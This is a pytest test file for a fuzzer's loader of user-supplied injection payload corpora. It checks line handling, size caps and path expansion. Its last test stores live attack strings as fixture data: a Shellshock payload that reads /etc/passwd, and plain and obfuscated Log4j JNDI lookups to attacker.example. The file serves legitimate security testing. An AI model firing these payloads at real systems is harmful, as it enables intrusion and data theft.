"""_load_extra_string_payloads — user-supplied corpus loader for the
`string` fuzz category. Added so engagement-specific second-order
injection corpora (Shellshock, Log4j JNDI, custom SSTI, regex bypass)
can be appended to the built-in STRING_FUZZ_VALUES without forking the
script.
"""

from __future__ import annotations

import os

import pytest


def test_returns_one_payload_per_non_empty_line(fuzzer_module, tmp_path):
    p = tmp_path / "corpus.txt"
    p.write_text("alpha\nbeta\ngamma\n", encoding="utf-8")
    out = fuzzer_module._load_extra_string_payloads(str(p))
    assert out == ["alpha", "beta", "gamma"]


def test_blank_lines_dropped(fuzzer_module, tmp_path):
    """Empty lines (including trailing-newline artifacts) are dropped so
    a corpus file that ends with \\n doesn't introduce an empty fuzz
    case at the end."""
    p = tmp_path / "corpus.txt"
    p.write_text("first\n\nsecond\n\n\n", encoding="utf-8")
    out = fuzzer_module._load_extra_string_payloads(str(p))
    assert out == ["first", "second"]


def test_whitespace_in_line_is_preserved(fuzzer_module, tmp_path):
    """Leading/trailing whitespace on a non-blank line can be intentional
    in a fuzz string (e.g., 'leading space matters here'); the loader
    must not strip it. Lines that are only whitespace are also kept —
    they're a useful fuzz case in their own right."""
    p = tmp_path / "corpus.txt"
    p.write_text("  leading-space\ntrailing-space  \n   \nactual\n", encoding="utf-8")
    out = fuzzer_module._load_extra_string_payloads(str(p))
    assert out == ["  leading-space", "trailing-space  ", "   ", "actual"]


def test_missing_file_raises_filenotfound(fuzzer_module, tmp_path):
    with pytest.raises(FileNotFoundError):
        fuzzer_module._load_extra_string_payloads(str(tmp_path / "does-not-exist.txt"))


def test_invalid_utf8_raises_unicode_decode_error(fuzzer_module, tmp_path):
    p = tmp_path / "bad.txt"
    p.write_bytes(b"valid utf8\n\xff\xfe not valid utf8\n")
    with pytest.raises(UnicodeDecodeError):
        fuzzer_module._load_extra_string_payloads(str(p))


def test_file_size_cap_enforced(fuzzer_module, tmp_path, monkeypatch):
    """Cap rejects pathologically large corpora before reading them into
    memory. Setting the cap to 100 bytes for the test so we don't have
    to write 10 MB to disk."""
    monkeypatch.setattr(fuzzer_module, "MAX_EXTRA_PAYLOADS_FILE_SIZE", 100)
    p = tmp_path / "huge.txt"
    p.write_text("a" * 200, encoding="utf-8")
    with pytest.raises(ValueError, match="bytes"):
        fuzzer_module._load_extra_string_payloads(str(p))


def test_payload_count_cap_enforced(fuzzer_module, tmp_path, monkeypatch):
    """Even within the file-size cap, a corpus with too many non-empty
    lines is rejected — protects fuzzer run time from a 9-million-line
    1-byte-per-line file."""
    monkeypatch.setattr(fuzzer_module, "MAX_EXTRA_PAYLOADS_COUNT", 5)
    p = tmp_path / "many.txt"
    p.write_text("\n".join(f"line{i}" for i in range(20)), encoding="utf-8")
    with pytest.raises(ValueError, match="non-empty lines"):
        fuzzer_module._load_extra_string_payloads(str(p))


def test_user_path_expansion(fuzzer_module, tmp_path, monkeypatch):
    """~/something gets expanded against $HOME so corpora that live in
    the user's home dir don't have to be passed as absolute paths."""
    monkeypatch.setenv("HOME", str(tmp_path))
    home_corpus = tmp_path / "corpus.txt"
    home_corpus.write_text("expanded\n", encoding="utf-8")
    out = fuzzer_module._load_extra_string_payloads("~/corpus.txt")
    assert out == ["expanded"]


def test_realistic_corpus_shellshock_and_log4j(fuzzer_module, tmp_path):
    """Sanity check: the loader passes through the exact bytes of common
    second-order injection payloads without mangling them."""
    p = tmp_path / "corpus.txt"
    p.write_text(
        "() { :;}; /bin/cat /etc/passwd\n"
        "${jndi:ldap://attacker.example/x}\n"
        "${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example/x}\n",
        encoding="utf-8",
    )
    out = fuzzer_module._load_extra_string_payloads(str(p))
    assert out == [
        "() { :;}; /bin/cat /etc/passwd",
        "${jndi:ldap://attacker.example/x}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example/x}",
    ]
